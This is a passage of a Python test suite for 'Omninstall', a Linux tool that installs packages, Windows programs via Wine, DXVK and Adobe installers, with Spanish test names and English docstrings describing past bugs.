        asked = []

        def api(url, **k):
            asked.append(url.split("/releases/")[1])
            return {"tag_name": "v1", "assets": [{"name": "app.AppImage", "browser_download_url": "https://github.com/a/b/x.AppImage", "size": 1}]}
        self.swap(links.windows, fetch_json=api, fetch=lambda *a, **k: b"")
        for path, want in (("", "latest"), ("/releases", "latest"), ("/releases/tag/v1.0", "tags/v1.0"), ("/releases/tag/app%2Fv1.0", "tags/app%2Fv1.0"), ("/releases/tag/app/v1.0", "tags/app%2Fv1.0")):
            asked.clear()
            links.resolve("https://github.com/a/b" + path)
            self.assertEqual(asked, [want], path)

    def test_el_enlace_dice_a_donde_va(self):
        """«google.com@bad.example» goes to bad.example, and it was shown as Google. And half a link was an internal error."""
        name, routes = links.resolve("https://google.com@malo.example/x.deb")
        said = json.dumps([name, *(r.view() for r in routes)], ensure_ascii=False)
        self.assertIn("malo.example", said)
        self.assertNotIn("Desde google.com", said)
        for bad in ("https://[abc", "https://", "https:///x.deb", "https://[::1/x"):
            self.assertIn("no es válido", self.fails(links.resolve, bad).text["es"], bad)
        for host, want in (("bbc.co.uk", "Bbc"), ("ana.github.io", "Ana"), ("web.whatsapp.com", "Whatsapp"), ("example.com", "Example"), ("1.2.3.4", "1.2.3.4"), ("localhost", "Localhost"), ("t.co", "T"), ("news.bbc.co.uk", "Bbc")):
            self.assertEqual(links.site_name(host), want)
        for url, want in (("https://flathub.org/es/apps/org.videolan.VLC/install", "org.videolan.VLC"), ("https://flathub.org/apps/org.videolan.VLC", "org.videolan.VLC"),
                          ("https://snapcraft.io/install/spotify/mint", "spotify"), ("https://snapcraft.io/spotify", "spotify")):
            self.assertEqual(links.resolve(url)[0], want, url)

    def test_nombre_de_la_version_en_los_repositorios(self):
        """LMDE says VERSION_CODENAME=faye, which no repository knows: Debian's is what they want."""
        for rel, want in (({"VERSION_CODENAME": "faye", "DEBIAN_CODENAME": "bookworm"}, "bookworm"), ({"VERSION_CODENAME": "wilma", "UBUNTU_CODENAME": "noble"}, "noble"),
                          ({"VERSION_CODENAME": "trixie"}, "trixie"), ({}, "")):
            self.swap(system, os_release=lambda: rel)
            self.assertEqual(system.codename(), want)

    def test_firefox_en_debian(self):
        for have, want in (({"firefox-esr"}, "firefox-esr"), ({"firefox", "firefox-esr"}, "firefox"), (set(), "firefox")):
            self.distro("apt", system, store, linux, has=lambda p: p in have, version=lambda p: "")
            self.assertIn(want, [w for s in store.routes_for(["native:firefox"], "Firefox")[0].build({}) for c in s.root or () for w in c], have)

    def test_instalar_lo_que_tiene_un_nombre_que_no_es_utf8(self):
        p = str(self.d) + "/a\udcf1o.ttf"
        with open(p, "wb") as f:
            f.write(b"\0\1\0\0" + b"\0" * 40)
        self.swap(linux, FONTS=self.d / "fuentes", which=lambda *a: None)
        job = self.does(linux.font_steps(inspector.inspect(p)))
        self.assertEqual((job.state, core.Registry.all()["font.a-o"]["name"]), ("done", "año"), job.error)
        core.Registry.put("x", name="X", kind="archive", paths=[p])
        self.assertEqual(core.Registry.all()["x"]["paths"], [p])                       # as it was
        self.assertIn(b"/a\xf1o.ttf", core.desktop_entry("x", "X", [p]).read_bytes())
        self.assertEqual(str(load_cli().local_path("file:///x/a%F1o%20b.deb")), "/x/a\udcf1o b.deb")
        self.assertEqual([core.readable(x) for x in ("a\udcf1o", "año", "\ud800x", "\udc81")], ["año", "año", "\ufffdx", "\ufffd"])
        # and in a terminal of another alphabet, what cannot be written does not stop the job
        r = subprocess.run([sys.executable, "-B", str(ROOT / "bin/omninstall"), "install", str(self.d) + "/no-\udcf1.deb"], stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=60,
                           env=dict(os.environ, LC_ALL="C", LANG="C", PYTHONUTF8="0", PYTHONCOERCECLOCALE="0"))
        self.assertNotIn(b"Traceback", r.stdout)

    def test_por_que_no_hubo_permiso(self):
        """127 from pkexec is «you said no», but also «this desktop cannot ask» and «there is no such command»."""
        self.programs(pkexec='echo "$DICE" >&2; exit "$SALE"')
        for says, code, want in (("Error executing command as another user: No authentication agent found.", 127, "agente de polkit"), ("Error executing command as another user: Not authorized", 127, "canceló"),
                                 ("", 127, "canceló"), ("", 126, "canceló"), ("sh: 1: nosexiste: not found", 127, "nosexiste"), ("E: roto", 100, "E: roto")):
            job = core.Job(core.T("x", "x"), [core.Step(core.T("x", "x"), [str(self.d / "bin/pkexec"), "algo"], env={"DICE": says, "SALE": str(code)})])
            core.work(job)
            self.assertEqual(job.state, "failed")
            self.assertIn(want, job.error["es"], (says, code))


    # --- P42: the terminal and the server, in places where nobody had looked
    def said(self, f, *a):
        """(what it returns or the error it gives, what it prints)."""
        with contextlib.redirect_stdout(io.StringIO()) as o, contextlib.redirect_stderr(o):
            try:
                r = f(*a)
            except core.OmninstallError as e:
                r = e
        return r, o.getvalue()

    def test_con_el_proxy_de_una_empresa(self):
        """With http_proxy and no no_proxy, the window did not open and the key of the session went to the proxy."""
        cli, seen = load_cli(), []
        s = socket.create_server(("127.0.0.1", 0))   # the proxy: it must hear nothing
        self.addCleanup(s.close)
        srv = server.make_server(0)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        info = {"port": srv.server_port, "token": server.TOKEN}
        self.swap(cli, cmd_gui=lambda *a: seen.append((cli.api(info, "GET", "/api/ping", timeout=5)["ok"], os.environ["no_proxy"])))
        self.swap(sys, argv=["omninstall"])
        for had, now in (({}, "127.0.0.1,localhost"), ({"NO_PROXY": "intranet"}, "intranet,127.0.0.1,localhost"), ({"no_proxy": "*"}, "*")):
            with unittest.mock.patch.dict(os.environ, {"http_proxy": f"http://127.0.0.1:{s.getsockname()[1]}"}):
                for k in ("no_proxy", "NO_PROXY"):
                    os.environ.pop(k, None)
                os.environ.update(had)
                cli.main()
            self.assertEqual(seen.pop(), (True, now))

    def test_servidor_de_una_sesion_que_acabo(self):
        """The server stays half an hour: started from ssh, or before you logged in again, it could not show the password window."""
        cli, code = load_cli(), server.CODE
        old, mine = self.d / "Xauth-old", self.d / "Xauth-mine"
        mine.touch()
        for env, info, renew in (({"DISPLAY": ":0"}, {"screen": None}, True), ({"DISPLAY": ":0"}, {"screen": ":0"}, False), ({}, {"screen": None}, False), ({}, {"screen": ":0", "xauthority": str(old)}, False),
                                 ({"WAYLAND_DISPLAY": "wayland-0", "XAUTHORITY": str(mine)}, {"screen": "wayland-0", "xauthority": str(old)}, True),
                                 ({"DISPLAY": ":0", "XAUTHORITY": str(old)}, {"screen": ":0", "xauthority": str(old)}, False),    # a new one would be the same: no use in renewing for ever
                                 ({"DISPLAY": ":0"}, {"screen": ":0", "xauthority": str(mine)}, False)):
            with unittest.mock.patch.dict(os.environ, env):
                for k in {"DISPLAY", "WAYLAND_DISPLAY", "XAUTHORITY"} - set(env):
                    os.environ.pop(k, None)
                self.assertIs(cli.outdated({"code": code, **info}), renew, (env, info))
        self.swap(server, RUN=self.d / "run")
        with unittest.mock.patch.dict(os.environ, {"DISPLAY": ":7", "XAUTHORITY": "/x/a"}):
            os.environ.pop("WAYLAND_DISPLAY", None)
            info = json.loads(server.write_run(1).read_text())
        self.assertEqual((info["screen"], info["xauthority"]), (":7", "/x/a"))

    def test_quitar_una_de_dos_que_se_llaman_igual(self):
        """«omninstall remove firefox» with two of them removed the first one, without a word."""
        cli, asked = load_cli(), []
        app = lambda iid, name: {"id": iid, "name": name, "version": core.T("1", "1"), "description": core.T("x", "x")}   # noqa: E731
        self.swap(uninstaller, inventory=lambda: {"omninstall": [app("omninstall:native.vlc", "VLC")], "pc": [app("pkg:firefox", "Firefox"), app("flatpak:org.mozilla.firefox", "Firefox"), app("pkg:vlc", "Reproductor")]},
                  preview=lambda i: asked.append(i) or {"blocked": core.T("no", "no")})
        for word, got in (("firefox", None), ("Firefox", None), ("pkg:firefox", "pkg:firefox"), ("org.mozilla.firefox", "flatpak:org.mozilla.firefox"), ("vlc", None), ("native.vlc", "omninstall:native.vlc"), ("reproductor", "pkg:vlc")):
            asked.clear()
            r, text = self.said(cli.cmd_remove, [word])
            self.assertIsInstance(r, core.OmninstallError)
            self.assertEqual(asked, [got] if got else [], word)
            if not got:
                self.assertIn("identificador", r.text["es"])
                self.assertIn("pkg:" + word.lower(), text)

    def test_quitar_omninstall_y_dejar_las_apps(self):
        """--keep-apps took away «open with» of the apps that stay; and a busy Omninstall was found out after removing the apps."""
        cli, conf = load_cli(), self.d / "mimeapps.list"
        text = "[Default Applications]\napplication/x-deb=omninstall.desktop;\ntext/x-nota=omninstall-nota.desktop;omninstall.desktop;gedit.desktop;\n"
        self.swap(cli, mimeapps=lambda: [conf])
        for apps, left in ((False, "text/x-nota=omninstall-nota.desktop;gedit.desktop;\n"), (True, "text/x-nota=gedit.desktop;\n")):
            conf.write_text(text)
            cli.drop_from_mimeapps(apps=apps)
            self.assertEqual(conf.read_text(), "[Default Applications]\n" + left)
        set_registry({"a": {"name": "A", "kind": "appimage"}})
        gone = []
        run = self.d / "server.json"
        run.write_text('{"port": 1}')
        self.swap(cli, cmd_remove=gone.append, run_file=lambda: run, api=lambda *a, **k: {"busy": True})
        r, _ = self.said(cli.remove_omninstall, ["--remove", "--yes"])
        self.assertIn("espera", r.text["es"])
        self.assertEqual(gone, [])

    def test_la_orden_abre_la_misma_copia_que_el_menu(self):
        """Set up again from a newer folder, the menu opened the new one and the command the old one."""
        cli = load_cli()
        old, other = self.d / "vieja/bin/omninstall", self.d / "suyo"
        old.parent.mkdir(parents=True)
        old.touch()
        other.touch()
        link = self.d / "bin/omninstall"
        self.swap(cli, setup_paths=lambda: (self.d / "menu", self.d / "icons/hicolor/scalable/apps", link), leave_old_name=lambda: None)
        self.swap(core, BIN=link.parent, DATA=self.d / "data", refresh_menu=lambda: None, which=lambda *n: None)
        for target, mine in ((old, True), (self.d / "no-existe", True), (other, False)):
            link.parent.mkdir(exist_ok=True)
            link.unlink(missing_ok=True)
            link.symlink_to(target)
            self.said(cli.cmd_setup, [])
            self.assertEqual(os.path.realpath(link), str(ROOT / "bin/omninstall") if mine else str(other))

    def test_la_terminal_dice_por_que_no(self):
        """A way that does not exist, a search without results and a file:// address: «there is no way to install it», nothing at all and «nothing found»."""
        cli, T = load_cli(), core.T
        ways = [core.Route("deb", T("Paquete", "Package"), None, "best", lambda o: []), core.Route("snap", T("Snap", "Snap"), None, "good", lambda o: [], why=T("Aquí no hay Snap.", "No Snap here."))]
        self.swap(cli, routes_for=lambda t, yes: ("x", ways))
        for rid, want in (("dbe", "son las de arriba"), ("snap", "Aquí no hay Snap.")):
            self.assertIn(want, self.said(cli.cmd_install, ["x", "--route=" + rid])[0].text["es"])
        with self.assertRaises(core.OmninstallError) as e:
            self.swap(links, file_routes=lambda card: ways)
            links.best_route_steps({}, "snap")
        self.assertIn("Aquí no hay Snap.", e.exception.text["es"])
        self.swap(store, search=lambda q: {"results": [], "errors": [{"source": "flathub", "error": T("Sin conexión.", "Offline.")}]})
        r, text = self.said(cli.cmd_search, ["nada"])
        self.assertIsInstance(r, core.OmninstallError)
        self.assertIn("flathub: Sin conexión." if core.LANG == "es" else "flathub: Offline.", text)
        cli = load_cli()
        (self.d / "mi app").mkdir()
        self.assertEqual(self.said(cli.routes_for, (self.d / "mi app").as_uri())[0][0], "mi app")

    def test_la_descarga_del_instalador_que_falla(self):
        """«wget -q» fails without a word: the one-command install ended there and nobody knew why."""
        self.programs(wget="exit 4", rm="exit 0", **{k: f'exec {shutil.which(k)} "$@"' for k in ("mktemp", "id", "python3")})
        env = {"PATH": str(self.d / "bin"), "HOME": str(self.d), "TMPDIR": str(self.d)}
        p = subprocess.run(["/bin/sh"], input=(ROOT / "install.sh").read_bytes(), env=env, capture_output=True, cwd=self.d, start_new_session=True)
        self.assertEqual(p.returncode, 1)
        self.assertIn("No se pudo descargar Omninstall", p.stderr.decode())

    def test_lo_guardado_de_internet(self):
        """With a full disk a search failed though the answer had come; half a file could be read; and with the clock wrong once, the old answer stayed for ever."""
        url, sent = "https://example.org/x.json", [b"[1]"]

        class Answer(io.BytesIO):
            geturl = lambda self: url   # noqa: E731
        self.swap(core, CACHE=self.d)
        self.swap(core.urllib.request, urlopen=lambda req, timeout: Answer(sent[0]))
        with unittest.mock.patch.object(core.os, "replace", side_effect=OSError(28, "No space left on device")):
            self.assertEqual(core.fetch(url, max_age=60), b"[1]")
        self.assertEqual(list((self.d / "http").iterdir()), [])
        self.assertEqual(core.fetch(url, max_age=60), b"[1]")
        sent[0] = b"[2]"
        self.assertEqual(core.fetch(url, max_age=60), b"[1]")
        f, = (self.d / "http").iterdir()
        os.utime(f, (time.time() + 9e6,) * 2)
        self.assertEqual(core.fetch(url, max_age=60), b"[2]")

    def test_zip_con_un_byte_cambiado(self):
        """One damaged byte asks for «zip file version 13.6», and the window said «internal error» instead of «it is damaged»."""
        f = make_zip(self.d / "a.zip", {"app/app.exe": b"MZ" * 50, "app/x.dll": b"MZ"}, stored=True)
        whole = f.read_bytes()
        at = whole.index(b"PK\1\2")
        for i in range(at, len(whole)):
            f.write_bytes(whole[:i] + bytes([whole[i] ^ 0x88]) + whole[i + 1:])
            self.assertIn("kind", inspector.inspect(str(f)), i)

    def test_clave_con_letras_raras(self):
        """A key with an «ñ» broke the answer instead of getting a «no»."""
        h = unittest.mock.Mock(headers={"X-Omninstall-Token": "contrase\xf1a"})
        self.assertFalse(server.Handler.authed(h))
        h.headers = {"X-Omninstall-Token": server.TOKEN}
        self.assertTrue(server.Handler.authed(h))
        with self.assertRaises(core.OmninstallError):
            server.api_open_path(unittest.mock.Mock(body=lambda: {"path": "~nadie/x.deb"}), {})

    def test_limpieza_manda_los_datos_a_la_papelera(self):
        """The uninstaller says «leftovers go to the Trash»; the cleaning tab deleted the same folders for good, and said it was done even when it was not."""
        d = core.HOME / ".var/app/org.prueba.Datos"
        d.mkdir(parents=True)
        self.addCleanup(shutil.rmtree, d, True)
        (d / "claves").write_text("x")
        self.swap(upkeep, leftovers=lambda: [{"path": str(d)}])
        step, = [x for x in upkeep.clean_steps([], [str(d), "/etc"]) if x.fn]
        step.fn(Ctx())
        self.assertFalse(d.exists())
        self.assertEqual([p.read_text() for p in (core.HOME / ".local/share/Trash/files").glob("org.prueba.Datos*/claves")], ["x"])


class TestEnUnMintLimpio(unittest.TestCase):
    """P53: what went wrong for a person who used it in a Linux Mint just installed."""
    swap = TestDetalles.swap

    def setUp(self):
        self.d = Path(tempfile.mkdtemp(dir=TMP))
        self.addCleanup(shutil.rmtree, self.d, True)

    def test_winrar_se_instala(self):
        """WinRAR's own installer was taken for a ready-made program: it was opened as such and never got its place in the menu."""
        def kind(text):
            p = self.d / "x.exe"
            make_pe(p)
            with open(p, "ab") as f:
                f.write(b"\0" * 64 + text)
            return formats.pe_info(p)["installer"]
        self.assertEqual(kind(b"WinRAR SFX\0Path=WinRAR\r\nSavePath\r\nSetup=uninstall.exe /setup\r\n"), "winrar")
        self.assertEqual(__import__("windows").SILENT["winrar"], ["/S"])                  # and it goes by itself, as the other installers
        self.assertEqual(kind(b"WinRAR SFX\0Setup=instalar.exe\r\nTempMode\r\nSilent=1\r\n"), "rarsfx")
        self.assertEqual(kind(b"WinRAR SFX\0Setup=setup.exe /x\r\nTempMode\r\n"), "rarsfx")
        self.assertEqual(kind(b"WinRAR SFX\0Setup=juego.exe\r\nTempMode\r\n"), None)   # a portable one
        self.assertEqual(kind(b"WinRAR SFX\0"), None)                                     # it only unpacks

    def system(self, name, tools=(), libs="", i386=False, has=lambda p: True):
        import system
        import windows
        self.swap(system, pm=lambda: pm, which=lambda *n: next((f"/usr/bin/{x}" for x in n if x in tools), None), dep=lambda *n: n[0])
        pm = system.PM(name)
        pm.has = has
        self.swap(windows, need=system.need, out=lambda argv, *a, **k: libs if "ldconfig" in argv[0] else "i386\n" if i386 else "")
        return windows

    def test_office_en_un_sistema_sin_librerias_de_32_bits(self):
        """Its engine has 32 bits: in a new system it did not even start, and without ntlm_auth its installer stopped with 0-2031."""
        w = self.system("apt")
        libs, ntlm = w.office_system()
        self.assertEqual(libs.root[0], ["dpkg", "--add-architecture", "i386"])
        self.assertIn("libgnutls30t64:i386", libs.root[-1])
        self.assertTrue(all(p.endswith(":i386") for p in libs.root[-1] if p.startswith("lib")))
        self.assertIn("winbind", ntlm.root[0])
        self.assertIn("--no-install-recommends", ntlm.root[0])
        self.assertIn("disable --now winbind", ntlm.root[-1][-1])                  # only ntlm_auth is wanted, not one more service
        all_ = "".join(f"\t{x} (libc6, hwcap: 1) => /lib/i386-linux-gnu/{x}\n" for x in w.LIBS32)
        self.assertEqual(self.system("apt", ("ntlm_auth",), all_).office_system(), [])   # it has it all: not even a password
        w = self.system("apt", ("ntlm_auth",), all_.replace("(libc6,", "(libc6,x86-64,"), i386=True)
        self.assertEqual(w.lacks32(), list(w.LIBS32))                              # those of 64 bits do not count
        self.assertEqual(len(w.office_system()[0].root), 1)
        for name, one in (("dnf", "gnutls.i686"), ("zypper", "libgnutls30-32bit"), ("pacman", "lib32-gnutls")):
            with self.subTest(name):
                self.assertIn(one, str(self.system(name).office_system()[0].root))
                self.assertIsNone(self.system(name).no_32bit())
        for name, say in (("pacman", "multilib"), ("apk", "web")):                 # it says why, before downloading 5 GB
            w = self.system(name, has=lambda p: False)
            self.swap(w, why_no_wine=lambda: None, old_office=lambda: None)
            why = next(r.why for r in w.office_routes() if r.id == "office-wine")
            self.assertIn(say, why["es"])

    def test_nombre_de_verdad(self):
        """«7z2606» and «tmnationsforever» were the names in the menu: when only the file has a name, the program says its own."""
        import windows
        key = "[Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Uninstall\\\\"

        def name(file, *said, card=None, found=()):
            d = Path(tempfile.mkdtemp(dir=self.d))
            (d / "system.reg").write_text("WINE REGISTRY Version 2\n" + "".join(f'{key}k{i}] 1\n"DisplayName"="{n}"\n"DisplayVersion"="{v}"\n\n' for i, (n, v) in enumerate(said)))
            return windows.own_name({"file": file, "name": card or inspector._nice(file), "version": ""}, d, found)
        self.assertEqual(name("7z2606-x64.exe", ("7-Zip 26.06 (x64)", "26.06")), ("7-Zip", "26.06"))
        self.assertEqual(name("tmnationsforever_setup.exe", ("TmNationsForever", "")), ("TmNationsForever", ""))
        self.assertEqual(name("x_setup.exe", ("Mi App version 2.1", "2.1"), ("Microsoft Visual C++ 2015 Redistributable (x86)", "14")), ("Mi App", "2.1"))
        self.assertEqual(name("x_setup.exe", ("Mi App 3D 12.0.1", "")), ("Mi App 3D", ""))
        self.assertEqual(name("x_setup.exe", ("2048", "2048")), ("2048", "2048"))           # never without a name
        self.assertEqual(name("x_setup.exe", ("A", "1"), ("B", "1")), ("x", ""))             # two: it is not known which
        self.assertEqual(name("x_setup.exe", found=[("Mi juego", "/x", [])]), ("Mi juego", ""))
        self.assertEqual(name("x_setup.exe", ("Otra", "1"), card="Notas"), ("Notas", ""))    # its file already said it

    def test_una_sola_app(self):
        """«The 1 apps it installed»."""
        cli = load_cli()
        self.swap(cli, idle_server=lambda: None)
        self.addCleanup(set_registry, core.Registry.all())
        for apps, es, en in (({"a": {"name": "Uno"}}, "la app que instaló: Uno", "the app it installed: Uno"),
                             ({"a": {"name": "Uno"}, "b": {"name": "Dos"}}, "las 2 apps que instaló: Uno, Dos", "the 2 apps it installed: Uno, Dos")):
            set_registry(apps)
            said = []
            self.swap(cli, say=lambda *t, said=said: said.append(t))
            with unittest.mock.patch.object(sys, "stdin", io.StringIO()), self.assertRaises(core.OmninstallError):
                cli.remove_omninstall(["--remove"])
            self.assertIn(es, said[0][0])
            self.assertIn(en, said[0][1])


class TestDirectX(unittest.TestCase):
    """The DirectX of the games is chosen by the graphics card: with one it cannot run, the game does not open."""
    ALL = {"VK_EXT_depth_clip_enable", "VK_EXT_robustness2", "VK_KHR_load_store_op_none", "VK_KHR_maintenance5", "VK_KHR_maintenance6", "VK_KHR_image_format_list"}

    def card(self, vulkan, *without, **k):
        return {"name": "GeForce X", "vulkan": vulkan, "has": self.ALL - set(without), **k}

    def test_la_version_segun_la_grafica(self):
        import directx
        for card, wine, want in ((self.card((1, 4)), (11, 0), "3.2.1"), (self.card((1, 3)), (10, 1), "3.2.1"),       # an old AMD: 1.3, with all it needs
                                 (self.card((1, 3), "VK_KHR_maintenance6"), (11, 0), "2.6.2"), (self.card((1, 4)), (9, 0), "2.6.2"),   # an old driver, an old Wine
                                 (self.card((1, 2)), (11, 0), "1.10.3"), (self.card((1, 1)), (11, 0), "1.10.3"),       # GeForce of 2012, Intel of 2012
                                 (self.card((1, 0)), (11, 0), None), (None, (11, 0), None), (self.card((1, 4)), (0, 0), None)):
            best = directx.fits(card, wine)
            self.assertEqual(best and best[0], want, (card, wine))
        for v in (*directx.DXVK, directx.VKD3D):
            self.assertRegex(v[1], r"^[0-9a-f]{64}$")   # it runs inside your Windows: never without a fingerprint, never «the latest»

    def test_directx_12_solo_donde_puede(self):
        import directx
        import windows
        for card, there in ((self.card((1, 4)), True), (self.card((1, 3), "VK_KHR_maintenance5"), False), (self.card((1, 2)), False), (None, False)):
            with mock.patch.object(directx, "graphics", return_value=card):
                self.assertEqual("directx12" in windows.components(), there)
                self.assertIn("directx", windows.components())

    def test_una_descarga_que_falla_se_repite(self):
        """Seen for real: the server of one file failed for a moment, and DirectX 12 was not added."""
        import windows
        fail = core.OmninstallError("x", "x")
        for turns, works in (([fail, None], True), ([fail] * 3, False)):   # and if it never works, it is said
            run = mock.Mock(side_effect=turns)
            with mock.patch.multiple(windows, download=mock.Mock(), settle=mock.Mock(), wine_run=run, WORK=TMP / "work-tricks"), mock.patch.object(windows.time, "sleep"):
                try:
                    windows.components_install(mock.Mock(), "/usr/bin/wine", TMP / "pfx", ["d3dcompiler_47"])
                    self.assertTrue(works)
                except core.OmninstallError:
                    self.assertFalse(works)
            self.assertEqual(run.call_count, len(turns))

    def test_la_grafica_que_usa_el_juego(self):
        import system
        cards = [{"kind": 1, "name": "Intel(R) UHD Graphics (TGL GT1)", "vulkan": [1, 4], "has": []}, {"kind": 2, "name": "NVIDIA GeForce GT 740M", "vulkan": [1, 2], "has": ["a"]},
                 {"kind": 4, "name": "llvmpipe (LLVM 20)", "vulkan": [1, 4], "has": []}]
        for n, name in ((3, "NVIDIA GeForce GT 740M"), (1, "Intel UHD Graphics")):   # the one on its own first, as DXVK does; and never the processor that pretends to be one
            with mock.patch.dict(system._card, clear=True), mock.patch.object(system.subprocess, "run", return_value=mock.Mock(stdout=json.dumps(cards[:n] if n > 1 else [cards[2], cards[0]]))):
                self.assertEqual(system.graphics()["name"], name)
        for bad in ("", "[]", json.dumps(cards[2:])):
            with mock.patch.dict(system._card, clear=True), mock.patch.object(system.subprocess, "run", return_value=mock.Mock(stdout=bad)):
                self.assertIsNone(system.graphics())
        with mock.patch.dict(system._card, clear=True):   # the real one of this PC, if there is one
            c = system.graphics()
            self.assertTrue(c is None or (c["vulkan"] >= (1, 0) and "VK_KHR_swapchain" in c["has"] and c["name"].isprintable()), c)

    def put(self, card, twelve=False, arch="win64", wine=(11, 0), before=()):
        """What stays in the Windows after adding it, with the copy done for real and packages like the true ones."""
        import directx
        import windows
        d = Path(tempfile.mkdtemp(dir=TMP))
        w = d / "pfx/drive_c/windows"
        for x in ("system32", *(["syswow64"] if arch == "win64" else [])):
            (w / x).mkdir(parents=True)
            for dll in directx.D3D + directx.D3D12:
                (w / x / f"{dll}.dll").write_bytes(b"MZ" + bytes(62) + (b"old dxvk" if dll in before else b"Wine builtin DLL"))
        mine = d / "mine.txt"
        mine.write_text("yours")
        (w / "system32/dxgi.dll").unlink()
        (w / "system32/dxgi.dll").symlink_to(mine)   # left there by a program

        def package(ctx, url, dest, digest=None):
            name = Path(dest).name.split(".tar")[0]
            top = d / name
            for bits in ("x64", "x86" if "vkd3d" in name else "x32"):
                (top / bits).mkdir(parents=True)
                for dll in directx.D3D12 if "vkd3d" in name else ("d3d10", "d3d10_1", *(x for x in directx.D3D if x != "d3d8" or "1.10" not in name)):
                    (top / bits / f"{dll}.dll").write_bytes(f"{name} {bits}".encode())
            Path(dest).parent.mkdir(parents=True, exist_ok=True)
            with tarfile.open(dest, "w:gz") as t:
                t.add(top, name)
            self.assertRegex(digest, r"^[0-9a-f]{64}$")
            return Path(dest)
        reg = {}

        def wine_run(ctx, prefix, argv, env, files=(), **k):
            if "regedit" in argv:
                reg.update(re.findall(r'^"\*(\w+)"=(\S+)', Path(argv[-1]).read_text(), re.M))
            else:
                subprocess.run(argv, check=True)
        ctx = core.Job(core.T("", ""), [])
        with mock.patch.object(directx, "graphics", return_value=card), mock.patch.object(directx, "wine_version", return_value=wine), mock.patch.object(directx, "download", package), \
                mock.patch.object(windows, "wine_run", wine_run), mock.patch.object(windows, "settle"):
            directx.install(ctx, "/w/bin/wine", d / "pfx", twelve)
        self.assertEqual(mine.read_text(), "yours")
        self.assertFalse((w / "system32/d3d10.dll").exists())   # DXVK 1.10.3 brings it, unfinished: Wine's own is the good one
        said = lambda f: f.read_bytes()[64:80].decode() or f.read_text()   # noqa: E731
        return reg, {x: {f.stem: said(f) for f in (w / x).glob("*.dll")} for x in ("system32", "syswow64") if (w / x).exists()}, ctx.notes[0]

    def test_queda_en_su_windows(self):
        reg, now, note = self.put(self.card((1, 2)), before=("d3d8",))
        self.assertEqual((now["system32"]["d3d11"], now["syswow64"]["d3d11"], now["system32"]["dxgi"]), ("dxvk-1.10.3 x64", "dxvk-1.10.3 x32", "dxvk-1.10.3 x64"))
        self.assertEqual((reg["d3d9"], reg["d3d11"], reg["dxgi"]), ('"native"',) * 3)
        self.assertEqual((reg["d3d8"], reg["d3d12"]), ('"builtin"', "-"))   # the d3d8 of a newer DXVK does not go with this one
        self.assertIn("1.10.3", note["es"])
        reg, now, _ = self.put(self.card((1, 4)), True)
        self.assertEqual((now["system32"]["d3d12core"], now["syswow64"]["d3d12"], now["syswow64"]["d3d8"]), ("vkd3d-proton-3.2 x64", "vkd3d-proton-3.2 x86", "dxvk-3.2.1 x32"))
        self.assertEqual(set(reg.values()), {'"native"'})
        reg, now, _ = self.put(self.card((1, 4)), arch="win32")
        self.assertEqual(now["system32"]["d3d9"], "dxvk-3.2.1 x32")
        self.assertNotIn("d3d12", reg)   # added before, it stays

    def test_sin_vulkan_el_de_wine(self):
        reg, now, note = self.put(None, before=("d3d9", "d3d11"))
        self.assertEqual((reg["d3d9"], reg["d3d11"], reg["d3d8"]), ('"builtin"', '"builtin"', "-"))
        self.assertIn("Vulkan", note["en"])
        with self.assertRaises(core.OmninstallError):
            self.put(self.card((1, 3), "VK_KHR_maintenance5"), True)
        with self.assertRaises(core.OmninstallError):
            self.put(self.card((1, 4)), True, wine=(9, 0))


class TestAdobe(unittest.TestCase):
    """Photoshop and the others: Adobe's official installer in LinDobe, with its permissions cut down and each program as one more of the system."""
    ASKS = "[Context]\nshared=network;ipc;\nsockets=x11;\ndevices=all;\nfilesystems=home;/media;xdg-data/applications:create;~/.var/app/other;\n\n[Session Bus Policy]\norg.freedesktop.Flatpak=talk\norg.freedesktop.Notifications=talk\n"
    FLATPAK = """#!/bin/sh
echo "$*" >> "$D/log"
case "$*" in
  *--show-metadata*) cat "$D/asks" ;;
  *--show-permissions*) cat "$D/gets" ;;
  "info "*) [ -e "$D/there" ] ;;
  *"install --user"*) case "$*" in uninstall*) rm -f "$D/there" ;; *) touch "$D/there" ;; esac ;;
  "remotes "*) echo flathub ;;
esac
"""

    def setUp(self):
        import adobe
        self.a, self.d, saved = adobe, Path(tempfile.mkdtemp(dir=TMP)), core.Registry.all()
        set_registry({})
        (self.d / "flatpak").write_text(self.FLATPAK)
        (self.d / "flatpak").chmod(0o755)
        (self.d / "asks").write_text(self.ASKS)
        (self.d / "gets").write_text("[Context]\nfilesystems=xdg-pictures;xdg-music;!home;\n\n[Session Bus Policy]\norg.freedesktop.Notifications=talk\norg.freedesktop.Flatpak=none\n")
        env = mock.patch.dict(os.environ, PATH=f"{self.d}:{os.environ['PATH']}", D=str(self.d))
        env.start()
        for f in (lambda: shutil.rmtree(self.d, True), lambda: shutil.rmtree(adobe.BOX, True), lambda: set_registry(saved), env.stop):
            self.addCleanup(f)

    def orders(self):
        return (self.d / "log").read_text().splitlines()

    def program(self, name):
        f = self.a.PREFIX / "drive_c/Program Files/Adobe" / name
        f.parent.mkdir(parents=True, exist_ok=True)
        make_pe(f)
        return f

    def install(self, tag="v1", **how):
        """Every step for real, except what comes from the Internet and opening the window."""
        def fetched(ctx, url, dest, digest=None):
            self.assertTrue(digest or url.startswith("https://prod-rel-ffc-ccm.oobesaas.adobe.com/"))
            dest = Path(dest)
            dest.parent.mkdir(parents=True, exist_ok=True)
            make_pe(dest)
            return dest
        job = core.Job(core.T("", ""), [])
        with mock.patch.object(self.a, "release", return_value=(tag, [{"name": "CCINSTALLER.flatpak", "browser_download_url": "https://x/y", "digest": "sha256:0"}])), \
                mock.patch.object(self.a, "download", fetched), mock.patch.object(self.a, "launch") as opened:
            for s in self.a.steps(**how):
                s.fn(job)
        return job, opened

    def test_que_instaladores_son(self):
        import windows
        card = {"kind": "exe", "name": "Adobe", "file": "Photoshop_Set-Up.exe", "path": "/x", "arch": "i386", "extra": {"installer": "other"},
                "publisher": "Adobe Inc.", "description": core.T("Adobe Installer", "Adobe Installer")}
        with mock.patch.object(self.a, "lacks", return_value=None):
            rs = windows.routes(card)
            self.assertEqual([r.id for r in rs], ["adobe", "photopea", "vm"])
            self.assertEqual(rs[0].level, "experimental")
            self.assertEqual(windows.routes({**card, "description": "Adobe Installer"})[0].id, "adobe")
